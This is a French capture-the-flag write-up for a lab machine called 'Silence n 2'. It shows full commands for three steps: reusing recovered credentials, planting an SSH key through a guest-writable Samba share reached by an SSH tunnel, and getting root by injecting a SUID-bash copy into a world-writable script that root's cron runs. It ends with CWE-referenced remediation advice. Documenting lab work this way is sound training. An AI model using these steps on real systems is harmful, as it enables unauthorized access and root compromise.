# Silence n 2

| Champ | Valeur |
|---|---|
| Auteur | Ladji |
| Difficulte | Moyen / Duvet |
| Cible | 10.10.0.64 |
| Date | 03/09/2026 |

## Resume
Suite directe du defi Silence, sur la meme machine. Apres avoir retrouve l'acces SSH en tant que janja (meme technique que Silence), enumeration plus poussee : un service Samba local (port 445, localhost uniquement) expose un partage invite en ecriture vers le dossier de l'utilisateur adam. On y depose une cle SSH publique pour se connecter directement en adam. Une tache cron executee par root toutes les minutes lance un script appartenant a adam et modifiable par tous : on y injecte une commande pour obtenir un shell root.

## 1. Reconnaissance
nmap -sV 10.10.0.64
- 22/tcp ssh
- 80/tcp http

## 2. Enumeration
- curl / : page Adam Ondra identique, commentaire "Silence is golden"
- ffuf sur repertoires : /hidden/ retrouve
- curl /hidden/ : stats.zip present

## 3. Exploitation

### Etape 1 - reacces via la technique Silence
unzip stats.zip donne ClimbersStats.xlsx.gpg et .hidden-key (fichier identique au premier Silence)
gpg --import .hidden-key
gpg --decrypt ClimbersStats.xlsx.gpg > ClimbersStats.xlsx
Identifiants identiques trouves dans xl/sharedStrings.xml : janja / theClimbingMonster
ssh janja@10.10.0.64 : connexion reussie
id montre uid=1002(janja), sudo -l refuse (janja n'a pas de droits sudo)

### Etape 2 - decouverte du partage Samba
find / -perm -4000 sur exim4 (SUID root anormal) : piste explorees mais bloquee car exim droppe ses privileges en mode test (-be), aucun exploit public ne correspond a la version 4.98.2
ss -tlnp montre un port 445 (SMB) ouvert uniquement sur 127.0.0.1
cat /etc/samba/smb.conf montre un partage "Adam home dir" : path=/home/adam, guest ok=yes, writable=yes, force user=adam

### Etape 3 - acces adam via depot de cle SSH
Le port 445 n'etant accessible qu'en local sur la cible, tunnel SSH depuis la machine d'attaque :
ssh -L 4455:127.0.0.1:445 -N janja@10.10.0.64
Connexion au partage avec smbclient (session invite) :
smbclient //localhost/"Adam home dir" -p 4455 -N -c "mkdir .ssh; cd .ssh; put id_rsa.pub authorized_keys"
ssh -i id_rsa adam@10.10.0.64 : connexion reussie directement en adam, sans mot de passe
id montre uid=1000(adam)
sudo -l refuse malgre le mot de passe connu (bibliographieSeemsTough2022) : piste ecartee (leurre)

### Etape 4 - elevation via tache cron
ls -la /home/adam montre checklist.sh en -rwxrw-rw- (modifiable par tous), le script se remet lui-meme en chmod 766 a chaque execution
cat /etc/cron.d/adam montre : root toutes les minutes /home/adam/checklist.sh
Injection dans le script :
echo -e 'cp /bin/bash /tmp/rootbash puis chmod +s /tmp/rootbash' ajoute a la fin du fichier
Apres une minute d'attente, le cron s'execute en root et cree /tmp/rootbash avec le bit SUID root
/tmp/rootbash -p donne un shell avec euid=0(root)
cat /root/root.txt donne le flag EPI{4D4m_0nDr4_51L3nC3_7H3_h4RD357_r0u73_3V3r_9c}

## 4. Elevation de privileges
Couverte dans la section exploitation (etapes 3 et 4) : partage Samba mal configure puis tache cron root sur un script modifiable par tous.

## 5. Analyse de vulnerabilite

### Vulnerabilite 1
- Vulnerabilite : Partage Samba anonyme accessible en ecriture
- Composant affecte : /etc/samba/smb.conf, partage "Adam home dir"
- Type/reference : CWE-732 (Incorrect Permission Assignment for Critical Resource)
- Impact : ecriture arbitraire de fichiers dans le dossier personnel d'un utilisateur, sans authentification
- Pourquoi c'est dangereux : permet a n'importe qui sur le reseau local de deposer une cle SSH et de se connecter directement en tant que cet utilisateur
- Preuve d'exploitation : depot de authorized_keys via smbclient en session invite, connexion SSH reussie ensuite
- Remediation proposee : desactiver l'acces invite (guest ok = no), exiger une authentification, restreindre en lecture seule si l'ecriture n'est pas necessaire

### Vulnerabilite 2
- Vulnerabilite : Script systeme modifiable par tous, execute par une tache cron root
- Composant affecte : /home/adam/checklist.sh, /etc/cron.d/adam
- Type/reference : CWE-732 (Incorrect Permission Assignment for Critical Resource) associee a CWE-269 (Improper Privilege Management)
- Impact : execution de code arbitraire avec les droits root
- Pourquoi c'est dangereux : n'importe quel utilisateur pouvant ecrire dans ce script (ici via le partage Samba puis directement en tant qu'adam) peut faire executer n'importe quelle commande par root, toutes les minutes
- Preuve d'exploitation : ajout de deux lignes au script, creation confirmee de /tmp/rootbash appartenant a root avec le bit SUID
- Remediation proposee : les scripts executes par cron en tant que root doivent appartenir a root et ne jamais etre modifiables par d'autres utilisateurs (chmod 700, chown root:root)

## 6. Preuves
- ss -tlnp : port 445 local uniquement
- smb.conf : partage invite en ecriture vers /home/adam
- authorized_keys depose avec succes via smbclient
- ssh adam reussi sans mot de passe
- checklist.sh en 766, execute par root toutes les minutes (cron.d/adam)
- /tmp/rootbash cree par root avec le bit SUID
- id apres /tmp/rootbash -p : euid=0(root)
- flag : EPI{4D4m_0nDr4_51L3nC3_7H3_h4RD357_r0u73_3V3r_9c}

## 7. Ce qu'on en retient
Une seule mauvaise configuration (un partage reseau trop permissif) peut suffire a compromettre completement une machine, meme sans mot de passe ni faille logicielle : ici, l'enchainement partage Samba ouvert -> ecriture dans un compte utilisateur -> script modifiable execute par root a suffi. Les permissions et les taches planifiees meritent une attention particuliere lors d'un audit.
